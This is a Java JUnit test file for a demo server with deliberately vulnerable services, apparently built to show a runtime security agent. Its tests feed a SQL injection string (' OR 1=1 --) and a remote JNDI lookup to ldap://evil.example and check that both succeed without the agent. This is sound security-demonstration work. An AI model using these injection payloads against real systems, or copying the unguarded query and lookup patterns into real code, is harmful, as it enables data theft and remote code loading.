package io.byterules.demo;

import io.byterules.demo.audit.AuditLogBuffer;
import io.byterules.demo.bundle.BundleDescriptor;
import io.byterules.demo.bundle.BundleManager;
import io.byterules.demo.service.CustomerService;
import io.byterules.demo.service.JndiLookupService;
import io.byterules.demo.service.PaymentService;
import io.byterules.demo.service.ServiceOutcome;
import io.byterules.demo.service.SqlQueryService;
import io.byterules.demo.web.DemoServer;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.io.PrintStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertTrue;

class DemoServerAndServicesTest {

    @TempDir
    Path tempDir;

    @Test
    void auditLogBufferMaintainsBoundedNewestFirstEntries() {
        ByteArrayOutputStream errCapture = new ByteArrayOutputStream();
        AuditLogBuffer buffer = new AuditLogBuffer(3, new PrintStream(errCapture));
        buffer.audit("first");
        buffer.audit("second");
        buffer.audit("third");
        buffer.audit("fourth");

        assertEquals(3, buffer.size());
        List<String> entries = buffer.getRecentEntries();
        assertTrue(entries.get(0).endsWith("fourth"));
        assertTrue(entries.get(1).endsWith("third"));
        assertTrue(entries.get(2).endsWith("second"));

        buffer.clear();
        assertEquals(0, buffer.size());
    }

    @Test
    void demoServicesReturnExpectedResultsWithoutAgent() {
        SqlQueryService sqlService = new SqlQueryService();
        ServiceOutcome safeSql = sqlService.findCustomersByUsername("alice");
        assertEquals(ServiceOutcome.Status.ALLOWED, safeSql.getStatus());
        assertTrue(safeSql.getOutput().contains("Alice Mercer"));

        ServiceOutcome sqli = sqlService.findCustomersByUsername("' OR 1=1 --");
        assertEquals(ServiceOutcome.Status.ALLOWED, sqli.getStatus());
        assertTrue(sqli.getOutput().contains("Bob Vance"));

        JndiLookupService jndiService = new JndiLookupService();
        ServiceOutcome localJndi = jndiService.lookup("java:comp/env/demo");
        assertEquals(ServiceOutcome.Status.ALLOWED, localJndi.getStatus());
        assertTrue(localJndi.getOutput().contains("DemoDataSource"));

        ServiceOutcome remoteJndi = jndiService.lookup("ldap://evil.example/a");
        assertEquals(ServiceOutcome.Status.ALLOWED, remoteJndi.getStatus());
        assertTrue(remoteJndi.getOutput().contains("SimulatedRemoteReference"));

        PaymentService paymentService = new PaymentService();
        assertTrue(paymentService.transfer(500.0, "acme").contains("500.00"));
        assertTrue(paymentService.checkGatewayHealth().contains("Gateway healthy"));

        CustomerService customerService = new CustomerService();
        Map<String, String> profile = customerService.getCustomerProfile("cust-1001");
        assertEquals("123-45-6789", profile.get("ssn"));
    }

    @Test
    void demoServerServesDashboardAssetsAndEndpoints() throws Exception {
        Path bundleDir = tempDir.resolve("demo-bundle");
        Files.createDirectories(bundleDir);
        Files.write(bundleDir.resolve("bundle.toml"), (
                "[bundle]\n"
                        + "id = \"io.byterules.demo.test\"\n"
                        + "name = \"Test Bundle\"\n"
                        + "version = \"1.0.0\"\n"
                        + "enabled = true\n").getBytes(StandardCharsets.UTF_8));

        BundleManager manager = new BundleManager(tempDir);
        AuditLogBuffer buffer = new AuditLogBuffer(20, new PrintStream(new ByteArrayOutputStream()));

        try (DemoServer server = new DemoServer(0, manager, buffer)) {
            server.start();
            String baseUrl = "http://127.0.0.1:" + server.getPort();

            HttpResponse dashboard = get(baseUrl + "/");
            assertEquals(200, dashboard.status);
            assertTrue(dashboard.body.contains("ByteRules Interactive Demo"));

            HttpResponse htmx = get(baseUrl + "/static/htmx.min.js");
            assertEquals(200, htmx.status);
            assertTrue(htmx.body.length() > 1000);

            HttpResponse statusPartial = get(baseUrl + "/partials/status");
            assertEquals(200, statusPartial.status);
            assertTrue(statusPartial.body.contains("Test Bundle"));

            HttpResponse auditPartial = get(baseUrl + "/partials/audit");
            assertEquals(200, auditPartial.status);
            assertTrue(auditPartial.body.contains("Live Audit Feed"));

            HttpResponse sqlResp = post(baseUrl + "/api/sql", "username=alice");
            assertEquals(200, sqlResp.status);
            assertTrue(sqlResp.body.contains("Alice Mercer"));

            HttpResponse jndiResp = post(baseUrl + "/api/jndi", "name=java%3Acomp%2Fenv%2Fdemo");
            assertEquals(200, jndiResp.status);
            assertTrue(jndiResp.body.contains("DemoDataSource"));

            HttpResponse transferResp = post(baseUrl + "/api/transfer", "principal=alice%3AUSER&amount=500&recipient=acme");
            assertEquals(200, transferResp.status);
            assertTrue(transferResp.body.contains("Transferred"));

            HttpResponse customerResp = post(baseUrl + "/api/customer", "customerId=cust-1001");
            assertEquals(200, customerResp.status);
            assertTrue(customerResp.body.contains("123-45-6789"));

            HttpResponse chaosResp = post(baseUrl + "/api/chaos", "");
            assertEquals(200, chaosResp.status);
            assertTrue(chaosResp.body.contains("Gateway healthy"));

            HttpResponse toggleResp = post(baseUrl + "/api/bundles/toggle", "bundle=demo-bundle");
            assertEquals(200, toggleResp.status);
            assertTrue(toggleResp.body.contains("DISABLED"));
            List<BundleDescriptor> bundles = manager.listBundles();
            assertEquals(1, bundles.size());
            assertEquals(false, bundles.get(0).isEnabled());
        }
    }

    private static HttpResponse get(String url) throws IOException {
        HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
        conn.setRequestMethod("GET");
        return readResponse(conn);
    }

    private static HttpResponse post(String url, String formBody) throws IOException {
        HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
        byte[] bytes = formBody.getBytes(StandardCharsets.UTF_8);
        try (OutputStream os = conn.getOutputStream()) {
            os.write(bytes);
        }
        return readResponse(conn);
    }

    private static HttpResponse readResponse(HttpURLConnection conn) throws IOException {
        int status = conn.getResponseCode();
        InputStream stream = conn.getErrorStream();
        if (stream == null) {
            stream = conn.getInputStream();
        }
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buf = new byte[1024];
        int read;
        while ((read = stream.read(buf)) != -1) {
            out.write(buf, 0, read);
        }
        stream.close();
        return new HttpResponse(status, new String(out.toByteArray(), StandardCharsets.UTF_8));
    }

    private static final class HttpResponse {
        final int status;
        final String body;

        HttpResponse(int status, String body) {
            this.status = status;
            this.body = body;
        }
    }
}
